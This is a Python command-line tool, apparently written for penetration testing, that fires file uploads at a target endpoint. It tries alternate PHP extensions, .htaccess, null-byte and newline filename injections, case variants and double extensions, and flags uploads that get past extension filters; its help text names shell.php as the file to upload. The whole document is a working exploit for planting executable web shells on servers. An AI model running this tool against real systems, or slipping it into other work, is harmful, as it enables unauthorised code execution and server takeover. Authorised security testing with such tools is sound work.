#!/usr/bin/env python3
"""
File Upload Vulnerability Tester
Tests various extension bypass techniques against an upload endpoint.
"""

import requests
import sys
import argparse
import os
from urllib.parse import urljoin

# List of extensions to test (based on the user's list)
PHP_EXTENSIONS = [
    ".php", ".php2", ".php3", ".php4", ".php5", ".php6", ".php7",
    ".phps", ".pht", ".phtm", ".phtml", ".pgif", ".shtml",
    ".htaccess", ".phar", ".inc", ".hphp", ".ctp", ".module"
]

# Additional extension tricks
EXTENSION_TRICKS = [
    "",  # original filename
    ".php%20", ".php%0a", ".php%0d%0a",  # whitespace/newline
    ".php%00.png", ".php\x00.png",        # null byte
    ".php%0a.png", ".php%0d%0a.png",      # newline with .png
    ".pHp5", ".pHp5.png",                 # case variation
    "Junk123png",                         # junk between
]

# Double extension combinations
DOUBLE_EXTENSIONS = [
    ".png.php",
    ".jpg.php",
    ".png.php.jpg",
    ".php%00.png%00.jpg",
    ".png.pHp5",
]

def build_filename(original_name, trick, double_ext=None):
    """
    Build a test filename based on original name and a trick.
    Example: original = "drup.php" -> with trick ".php%00.png" -> "drup.php%00.png"
    """
    base, ext = os.path.splitext(original_name)
    if double_ext:
        # Replace the original extension with the double extension pattern
        return base + double_ext
    else:
        if trick.startswith('.'):
            return base + trick
        else:
            return base + ext + trick

def test_upload(url, file_path, filename, field_name, verbose=False):
    with open(file_path, 'rb') as f:
        files = {field_name: (filename, f, 'application/octet-stream')}
        try:
            resp = requests.post(url, files=files, allow_redirects=False, timeout=10)
            if verbose:
                print(f"  → Status: {resp.status_code}")
                print(f"  → Response snippet: {resp.text[:200]}")
            if 200 <= resp.status_code < 400:
                error_indicators = ['error', 'invalid', 'not allowed', 'forbidden', 'extension']
                if not any(ind in resp.text.lower() for ind in error_indicators):
                    return True
        except Exception as e:
            if verbose:
                print(f"  → Error: {e}")
    return False

def main():
    parser = argparse.ArgumentParser(description="Test file upload vulnerabilities with various extension tricks")
    parser.add_argument("url", help="Target upload URL (e.g., http://target.com/upload.php)")
    parser.add_argument("file", help="Local file to upload (e.g., shell.php or test.jpg)")
    parser.add_argument("-v", "--verbose", action="store_true", help="Show detailed output")
    parser.add_argument("--field", default="file", help="Form field name for the file (default: 'file')")
    parser.add_argument("-s", "--only-success", action="store_true", help="Show only succeeded test filenames")
    args = parser.parse_args()

    original_filename = os.path.basename(args.file)
    success_count = 0
    total = 0

    if not args.only_success:
        print(f"[*] Testing upload endpoint: {args.url}")
        print(f"[*] Using local file: {args.file}")
        print(f"[*] Original filename: {original_filename}\n")

    # Collect all test names
    test_names = []
    for ext in PHP_EXTENSIONS + EXTENSION_TRICKS:
        test_names.append((build_filename(original_filename, ext), ext))
    for double in DOUBLE_EXTENSIONS:
        test_names.append((build_filename(original_filename, None, double), double))

    # Run tests
    for idx, (test_name, desc) in enumerate(test_names, 1):
        total += 1
        if not args.only_success:
            print(f"[>] Testing ({idx}/{len(test_names)}): {test_name}")
        success = test_upload(args.url, args.file, test_name, args.field, args.verbose)
        if success:
            success_count += 1
            if args.only_success:
                print(test_name)
            else:
                print(f"[✓] SUCCESS: {test_name}")
        elif not args.only_success:
            print(f"[✗] Failed: {test_name}")

    if not args.only_success:
        print(f"\n[+] Done. {success_count}/{total} tests returned success (potential bypass).")
    else:
        print(f"\n[+] Total succeeded: {success_count}/{total}")

if __name__ == "__main__":
    main()
